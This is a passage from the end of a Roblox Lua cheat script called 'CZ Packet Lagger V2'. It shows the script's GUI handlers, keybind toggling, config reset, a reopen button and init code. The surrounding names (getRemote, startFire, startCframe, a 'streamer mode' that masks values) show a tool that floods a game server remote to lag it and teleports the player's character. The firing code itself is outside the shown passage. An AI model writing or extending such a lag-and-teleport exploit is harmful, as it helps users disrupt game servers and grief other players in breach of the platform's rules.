    cfStudsBox.Text = maskText(cfg.studs)
    saveConfig()
end)
cfStudsBox.Focused:Connect(function()
    cfStudsBox.Text = tostring(cfg.studs)
end)

cfDelayBox.FocusLost:Connect(function()
    local v = tonumber((cfDelayBox.Text:gsub("[^%d%.%-]", "")))
    cfg.delay = math.max(0.01, v or cfg.delay or 0.1)
    cfDelayBox.Text = maskText(cfg.delay)
    saveConfig()
end)
cfDelayBox.Focused:Connect(function()
    cfDelayBox.Text = tostring(cfg.delay)
end)

-- CFrame toggle
bindTap(cfToggle, function()
    cfg.cframeEnabled = not cfg.cframeEnabled
    saveConfig()
    paintCFrame()
    if on then
        if cfg.cframeEnabled then startCframe() else stopCframe() end
    end
end)

-- Streamer toggle
bindTap(stToggle, function()
    cfg.streamerMode = not cfg.streamerMode
    saveConfig()
    paintStreamer()
end)

-- Keybind bind/clear
bindTap(kbBind, function()
    listeningForKb = not listeningForKb
    updateKbLabel()
end)

bindTap(kbClear, function()
    cfg.keybind = "None"
    listeningForKb = false
    updateKbLabel()
    saveConfig()
end)

-- Reset
bindTap(resetBtn, function()
    cfg.value         = DEFAULT_VALUE
    cfg.studs         = 8
    cfg.delay         = 0.1
    cfg.keybind       = "V"
    cfg.cframeEnabled = false
    cfg.streamerMode  = false
    Packet.value      = DEFAULT_VALUE
    box.Text          = maskText(DEFAULT_VALUE)
    cfStudsBox.Text   = maskText(8)
    cfDelayBox.Text   = maskText(0.1)
    paintCFrame()
    paintStreamer()
    updateKbLabel()
    saveConfig()
    if fireserving then stopFire() startFire() end
end)

plr.CharacterRemoving:Connect(function()
    stopCframe()
end)

-- ============= INPUT =============
UserInputService.InputBegan:Connect(function(input, processed)
    local kc = input.KeyCode
    if kc == Enum.KeyCode.Unknown then return end

    if listeningForKb then
        if kc == Enum.KeyCode.Escape then
            listeningForKb = false
            updateKbLabel()
            return
        end
        if input.UserInputType == Enum.UserInputType.Keyboard then
            cfg.keybind = kc.Name
            listeningForKb = false
            updateKbLabel()
            saveConfig()
            return
        end
        return
    end

    if processed then return end
    if UserInputService:GetFocusedTextBox() then return end

    if kc == Enum.KeyCode.LeftControl then
        main.Visible = not main.Visible
        if not main.Visible then closeSettings() end
        return
    end

    local kbEnum
    if cfg.keybind and cfg.keybind ~= "None" and cfg.keybind ~= "" then
        local ok, val = pcall(function() return Enum.KeyCode[cfg.keybind] end)
        if ok then kbEnum = val end
    end
    if kbEnum and kc == kbEnum then
        setOn(not on)
    end
end)

-- ============= REMOTE INIT =============
task.spawn(function()
    local r = getRemote()
    if alive and r then Packet.remote = r end
end)

-- ============= REOPEN PILL =============
local pill = Instance.new("TextButton")
pill.Name = "CZPacketReopen"
pill.Size = UDim2.fromOffset(130, 32)
pill.Position = UDim2.new(0.5, -65, 1, -86)
pill.BackgroundColor3 = C.bg
pill.BorderSizePixel = 0
pill.Text = "CZ Packet V2"
pill.TextColor3 = C.purple3
pill.Font = Enum.Font.GothamBlack
pill.TextSize = 11
pill.Visible = false
pill.ZIndex = 100
pill.Parent = screen
corner(pill, 11)
stroke(pill, C.purple2, 1.2, 0.3)

pill.MouseButton1Click:Connect(function()
    main.Visible = true
    pill.Visible = false
    main.Position = UDim2.new(0.5, -MAIN_W/2, 0.5, -MAIN_H/2)
end)

main:GetPropertyChangedSignal("Visible"):Connect(function()
    pill.Visible = not main.Visible
end)

-- ============= DESTROY =============
function Packet.Destroy()
    alive = false
    stopFire()
    stopCframe()
    stopPulse()
    pcall(function() screen:Destroy() end)
    if _G.__CZPacketLaggerV2 == Packet then _G.__CZPacketLaggerV2 = nil end
end

-- ============= INIT =============
paintOn()
paintCFrame()
paintStreamer()
updateKbLabel()
box.Text = maskText(Packet.value)
cfStudsBox.Text = maskText(cfg.studs)
cfDelayBox.Text = maskText(cfg.delay)

print("[CZ Packet Lagger V2] loaded · " .. CONN_COUNT .. " connections · by weekly & monthly")